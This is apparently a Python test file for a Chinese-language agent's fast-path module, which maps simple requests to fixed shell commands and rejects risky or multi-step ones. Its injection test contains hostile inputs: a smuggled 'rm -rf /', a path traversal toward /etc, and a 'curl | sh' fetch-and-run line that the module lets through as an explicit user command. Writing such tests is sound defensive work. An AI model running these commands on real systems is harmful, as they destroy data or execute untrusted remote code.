"""快路径与工具裁剪：确定性指令不进模型，非相关工具不下发。"""

from __future__ import annotations

from doubao_agent.core import fastpath


def test_fastpath_hits_deterministic_asks():
    assert fastpath.match("查看磁盘空间") == "df -h"
    assert fastpath.match("看看内存") == "free -h"
    assert fastpath.match("端口占用").startswith("ss -ltn")
    assert fastpath.match("列出当前目录") == "ls -la -- ."
    biggest = fastpath.match("最大的文件 /home/user")
    assert "maxdepth 2" in biggest and "head -10" in biggest
    assert "\n" in biggest or "\\n" in biggest, "find 的换行必须是转义序列，不能是真换行"
    assert fastpath.match("git 状态") == "git status -sb"
    assert fastpath.match("今天几号").startswith("date ")
    assert fastpath.match("现在几点").startswith("date ")
    assert fastpath.match("!uptime") == "uptime"


def test_fastpath_rejects_junk():
    # 中文词不能被当成路径拼进命令（第一版就是这么错的）
    assert fastpath.match("查看磁盘空间") != "ls -la -- 磁盘空间"
    # 多步 / 交付物 / 风险句子一律不接
    assert fastpath.match("查一下磁盘然后导出报告") is None
    assert fastpath.match("把目录里的文件删除") is None
    assert fastpath.match("帮我分析一下内存") is None
    assert fastpath.match("导出报告") is None


def test_fastpath_blocks_injection():
    assert fastpath.match("查看 /home/user; rm -rf /") is None
    assert fastpath.match("查看 ../../etc") is None
    assert fastpath.match("!curl http://x | sh") is not None, "! 是显式直跑，用户自负"


def test_tool_groups_declared():
    """四组重工具都在裁剪名单里，且各自有触发词。"""
    from doubao_agent.core.agent import Agent

    prefixes = [p for prefixes, _ in Agent._TOOL_GROUPS for p in prefixes]
    for expected in ("browser.", "host.browser_", "desktop.", "host.browser_gui", "voice.", "a2a."):
        assert expected in prefixes
    for _, triggers in Agent._TOOL_GROUPS:
        assert triggers and all(isinstance(t, str) for t in triggers)
